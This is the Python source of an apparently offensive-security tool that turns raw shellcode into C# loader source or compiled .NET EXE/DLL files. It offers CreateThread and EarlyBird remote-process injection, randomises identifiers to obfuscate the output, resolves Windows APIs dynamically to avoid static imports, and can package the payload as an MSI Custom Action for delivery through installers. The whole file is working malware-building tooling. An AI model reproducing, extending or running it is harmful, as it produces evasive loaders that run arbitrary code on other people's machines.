#!/usr/bin/env python3
#
# .NET Shellcode Loader Generator
# Takes raw shellcode on input, produces .NET Assembly (EXE/DLL) or C# source on output.
#
# Usage:
#     py generateLoader.py calc64.bin -o loader.exe -c x64
#     py generateLoader.py calc64.bin -o loader.dll -c x64 -M -m RunAction
#     py generateLoader.py calc64.bin -o loader.cs
#     py generateLoader.py calc64.bin
#

import argparse
import os
import random
import re
import string
import subprocess
import sys
import tempfile

from jinja2 import Environment, FileSystemLoader

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
TEMPLATES_DIR = os.path.join(SCRIPT_DIR, "templates")

COMPILERS = {
    "v2": r"v2.0.50727",
    "v4": r"v4.0.30319",
}

BANNER = """:: .NET Shellcode Loader Generator ::
    Generates C# shellcode loader source code and optionally compiles it via csc.exe
    Uses DynamicPInvoke for WinAPI resolution (no static P/Invoke imports)
"""

EPILOG = """
------------------------------------------------------------------------------------------------------------------------
USE CASES:

1) Generate C# source code for in-process shellcode loader (prints to stdout):
    cmd> py generateLoader.py calc64.bin

2) Save C# source to file (no compilation):
    cmd> py generateLoader.py calc64.bin -o loader.cs

3) Compile shellcode into .NET EXE with EarlyBird remote injection:
    cmd> py generateLoader.py calc64.bin -o loader.exe -c x64 -t earlybird

4) Compile shellcode into .NET DLL for reflective loading:
    cmd> py generateLoader.py calc64.bin -o loader.dll -c x64 -dv v4

5) Compile .NET DLL for MSI Custom Action (via MakeSfxCA):
    cmd> py generateLoader.py calc64.bin -o loader.dll -c x64 -dv v2 -M -m RunAction

6) Compile 32-bit EarlyBird EXE with .NET v2:
    cmd> py generateLoader.py calc86.bin -o loader.exe -c x86 -dv v2 -t earlybird

------------------------------------------------------------------------------------------------------------------------
"""


def find_csc(arch, dotnet_ver):
    ver = COMPILERS[dotnet_ver]
    windir = os.environ.get("WINDIR", r"C:\Windows")
    suffix = "64" if arch == "x64" else ""
    return os.path.join(windir, "Microsoft.NET", f"Framework{suffix}", ver, "csc.exe")


def format_shellcode(data):
    return ", ".join(f"0x{b:02x}" for b in data)


def generate(args):
    with open(args.inputFile, "rb") as f:
        raw = f.read()

    if len(raw) == 0:
        sys.exit("[!] Shellcode file is empty.")

    shellcode_bytes = format_shellcode(raw)

    output = args.output
    is_cs = output and output.lower().endswith(".cs") if output else False
    is_dll = output and output.lower().endswith(".dll") if output else False
    is_exe = output and output.lower().endswith(".exe") if output else False

    if output and not is_cs and not is_dll and not is_exe:
        sys.exit("[!] Output must end with .cs, .dll or .exe")

    env = Environment(
        loader=FileSystemLoader(TEMPLATES_DIR), keep_trailing_newline=True
    )
    template = env.get_template(f"{args.type}.cs.j2")

    cs_code = template.render(
        namespace=args.namespace,
        classname=args.classname,
        method=args.method,
        shellcode_bytes=shellcode_bytes,
        msi_mode=args.msi_mode,
        exe_mode=is_exe,
    )

    symbols = sorted(set(re.findall(r"\bobf_\w+", cs_code)), key=len, reverse=True)
    used = set()
    for sym in symbols:
        while True:
            rnd = random.choice(string.ascii_lowercase) + "".join(
                random.choices(
                    string.ascii_letters + string.digits, k=random.randint(6, 12)
                )
            )
            if rnd not in used:
                break
        used.add(rnd)
        cs_code = cs_code.replace(sym, rnd)

    if not output:
        print(cs_code)
        return

    if is_cs:
        with open(output, "w", encoding="utf-8") as f:
            f.write(cs_code)
        print(f"[+] C# source saved: {output}")
        return

    cs_path = tempfile.mktemp(suffix=".cs")
    try:
        with open(cs_path, "w", encoding="utf-8") as f:
            f.write(cs_code)

        csc = find_csc(args.compile, args.dotnet_ver)
        if not os.path.isfile(csc):
            sys.exit(f"[!] csc.exe not found at: {csc}")

        target = "library" if is_dll else "winexe"
        cmd = [csc, f"/target:{target}", f"/out:{output}", "/o+"]

        if args.msi_mode:
            ref_dll = os.path.join(
                SCRIPT_DIR,
                "..",
                "tools",
                "wix",
                "Microsoft.Deployment.WindowsInstaller.dll",
            )
            ref_dll = os.path.normpath(ref_dll)
            if not os.path.isfile(ref_dll):
                sys.exit(f"[!] MSI reference DLL not found: {ref_dll}")
            cmd.append(f"/r:{ref_dll}")

        cmd.append(cs_path)

        print(f"[+] Compiling with: {os.path.basename(csc)} ({args.dotnet_ver})")
        result = subprocess.run(cmd, capture_output=True, text=True, check=False)

        if result.stdout.strip():
            print(result.stdout.strip())
        if result.stderr.strip():
            print(result.stderr.strip(), file=sys.stderr)

        if not os.path.isfile(output):
            sys.exit("[!] Compilation failed - output not produced.")

        print(f"[+] Built: {output} ({os.path.getsize(output)} bytes)")

    finally:
        if os.path.isfile(cs_path):
            os.remove(cs_path)


def main():
    parser = argparse.ArgumentParser(
        description=BANNER,
        epilog=EPILOG,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )

    parser.add_argument("inputFile", help="Input raw shellcode .bin file path")

    build = parser.add_argument_group("Build options")
    build.add_argument(
        "-t",
        "--type",
        choices=["createthread", "earlybird"],
        default="createthread",
        help="Shellcode injection technique. Default: createthread",
    )
    build.add_argument(
        "-o",
        "--output",
        metavar="PATH",
        help="Output path. Extension determines action: .cs = source only, .dll/.exe = compile. "
        "Default: print C# source to stdout",
    )
    build.add_argument(
        "-c",
        "--compile",
        choices=["x86", "x64"],
        default="x64",
        help="Architecture for csc.exe compilation. Default: x64",
    )
    build.add_argument(
        "-dv",
        "--dotnet-ver",
        choices=["v2", "v4"],
        default="v4",
        help="Use specific .NET version for compilation. Default: v4",
    )

    modes = parser.add_argument_group("Operation modes")
    modes.add_argument(
        "-M",
        "--msi-mode",
        action="store_true",
        help="Produce assembly for MSI Custom Action (adds [CustomAction] attribute)",
    )
    modes.add_argument(
        "-m",
        "--method",
        default="RunAction",
        metavar="NAME",
        help="MSI CustomAction entry point method name. Only with -M. Default: RunAction",
    )

    obfusc = parser.add_argument_group("Obfuscation options")
    obfusc.add_argument(
        "-N",
        "--namespace",
        default="CustomActions",
        metavar="NAME",
        help="C# namespace name. Default: CustomActions",
    )
    obfusc.add_argument(
        "-C",
        "--classname",
        default="CustomAction",
        metavar="NAME",
        help="C# class name. Default: CustomAction",
    )

    args = parser.parse_args()
    generate(args)


if __name__ == "__main__":
    main()
